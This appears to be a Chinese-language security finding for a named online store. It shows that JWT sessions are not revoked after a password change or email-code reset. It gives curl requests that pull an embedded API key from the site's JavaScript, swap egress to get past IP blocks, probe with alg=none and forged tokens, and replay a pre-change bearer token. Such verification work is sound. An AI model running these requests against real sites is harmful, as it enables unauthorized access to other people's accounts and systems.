# 口令修改/重置后旧 Bearer 会话未吊销（无状态 JWT 认证生命周期缺陷）

## 前置条件
- 目标为 hsagamestore.com 类自研商城：FastAPI 风格 `/api/*`，SPA 主包 `/simg/w2/web2.app.<hash>.js` 内明文 64 位 `X-API-Key`（**随构建轮换，必须现取，勿抄死值**）。
- 一枚「改密之前」签发的有效 Bearer（模拟 token 已泄露场景）+ 该账号口令（用于真实触发一次改密）。
- 出口：本机 IPv4 直连（`socket.getaddrinfo` 锁 `AF_INET`、`requests trust_env=False, proxies=None`，或 `curl --noproxy '*'`），带桌面浏览器 UA。该站对出口 IP 敏感：直连被 IP 级封（nginx HTML 403/162B 或 TLS EOF）时改走平台记录代理，并把基线重跑一遍。

## 0. 现取 X-API-Key
```bash
BASE=https://hsagamestore.com
JS=$(curl -sS --noproxy '*' "$BASE/" | grep -oE '/simg/[^"]*web2\.app\.[0-9a-f]+\.js' | head -1)
curl -sS --noproxy '*' "$BASE$JS" -o app.js
K=$(grep -oE '[0-9a-f]{64}' app.js | head -1)
echo "$K"
```

## 1. 先做基线（排除边缘兜底/全局封锁）
```
GET /api/store-status        -> 200 / 96B
GET /api/zz-<random>         -> 404 / 22B {"detail":"Not Found"}
不带 X-API-Key 打任一 /api -> 403（key 是唯一准入判据）
```

## 2. 登录拿「改密前」token —— 关键：先存下来
```bash
curl -sS --noproxy '*' -X POST "$BASE/api/app/login" \
  -H "X-API-Key: $K" -H 'Content-Type: application/json' \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36' \
  -d '{"email":"<ACCOUNT_EMAIL>","password":"<OLDPWD>"}'
```
期望 `200 / 342B`：
```json
{"success":true,"message":"Login successful","access_token":"eyJ...","user":{"user_id":752940419,...}}
```
把 `access_token` 存为 **T_OLD**；base64url 解码 payload 记录 `sub` / `iat` / `exp`（本实例 `exp-iat = 2592000s ≈ 30 天`）。

## 3. 改密前自证 T_OLD 可用
```
GET /api/account/info
X-API-Key: <K>
Authorization: Bearer <T_OLD>
```
期望 `200 / 102B`：`{"success":true,"user_id":"752940419","email":"...","username":"..."}`

## 4. 真实改密
```
POST /api/app/change-password
X-API-Key: <K>
Authorization: Bearer <当前有效 token>
Content-Type: application/json

{"user_id":<与 token.sub 严格相等的数值>,"old_password":"<OLDPWD>","new_password":"<NEWPWD>"}
```
期望 `200 / 126B`：`{"success":true,"message":"...အောင်မြင်ပါသည်။"}`

同端点族的门（实测都在位，用于排除「口令随便改」的误判）：
| 变体 | 回显 |
|---|---|
| `old_password` 错误 | 400 / 109B 旧口令校验失败文案 |
| `user_id` 填别人 / 字符串型 / -1 / 站主 uid | 403 / 63B「Login ပြန်ဝင်ပါ」（必须严格等于 token.sub） |
| 缺字段 | 422 / 170B |

## 5. 证明改密真落库（**不能省**，否则无法排除“空操作”）
```
POST /api/app/login {"email":"<EMAIL>","password":"<NEWPWD>"} -> 200 / 342B Login successful
POST /api/app/login {"email":"<EMAIL>","password":"<OLDPWD>"} -> 401 / 55B {"success":false,"message":"Invalid email or password"}
```
⇒ 口令确实换了。

## 6. 决定性判据：旧 token 仍有效
```
GET /api/account/info
X-API-Key: <K>
Authorization: Bearer <T_OLD>       # 必须是改密之前签发的那个
```
期望 `200 / 102B` 且 `user_id` / `email` / `username` 与账号一致 ⇒ **会话未吊销**。

## 7. 第二条口令写口（免登录邮箱码重置）同样不吊销
```
POST /api/auth/password/reset
X-API-Key: <K>
Content-Type: application/json

{"email":"<EMAIL>","code":"<邮箱收到的 6 位码>","new_password":"<NEWPWD2>"}
```
期望 `200 / 325B`：`{"success":true,"message":"...","access_token":"eyJ...","user":{...}}`

复核：
- 新口令登录 → 200；上一轮口令登录 → 401（证明重置真生效）
- 再用 **T_OLD** 打 `GET /api/account/info` → 仍 `200 / 102B`

重置端点自身的门（实测在位）：`code=""` 或随机 6 位 → 200/68B「Code မှားနေပါတယ်」；拿 A 邮箱收到的真码去改 B 邮箱 → 200/74B「Code မတောင်းရသေးပါ」（码绑定 email）。

## 判据汇总
| 检查 | 漏洞成立 | 已修复 |
|---|---|---|
| 改密后 T_OLD 打 /api/account/info | 200 + 真实 user_id | 401/403 |
| 改密后新口令 | 200 | — |
| 改密后旧口令 | 401 | — |
| 重置口令后 T_OLD | 200 | 401/403 |

## 常见假阳性 / 假阴性
1. **用改密后重新登录的新 token 测 → 必然 200，这是假阳性**。必须保存并使用 `iat` 早于改密时刻的 T_OLD。
2. 没做第 5 步就下结论：可能改密是空操作/接口只回显成功。必须验证「新口令可登、旧口令 401」。
3. 若 `/api/account/info` 对任意伪造 token 都 200，则本项应降级为「端点不校验会话」。先跑阴性对照：篡改 payload / `alg=none` / 空密钥共 9 变体（本目标历史 intent#60802 实测）→ 一律 44B「login required」，证明它逐 token 校验 HS256 签名，200 说明这枚旧签名 token 服务端仍认。
4. X-API-Key 过期（构建轮换）会让全站 403，看起来像“会话失效”，其实是 key 错 —— 回首页重新 grep。
5. 看 `exp`：本实例约 30 天则危害成立；若只有几分钟则危害有限，别夸大。

## 边界（如实标注）
- 只验证了**读**口 `/api/account/info`；未验证旧 token 能否继续调写口（未做写操作以免污染数据）。
- 未验证 `/api/sessions/signout` 之类「登出所有设备」接口是否能作废无状态 JWT。

## 影响
token 一旦泄露（XSS / 日志 / 代理 / 客户端本地存储），受害者无论是「自己改密」还是「走邮件验证码重置」都无法踢掉攻击者会话，攻击窗口最长持续到 JWT `exp`（本实例约 30 天）。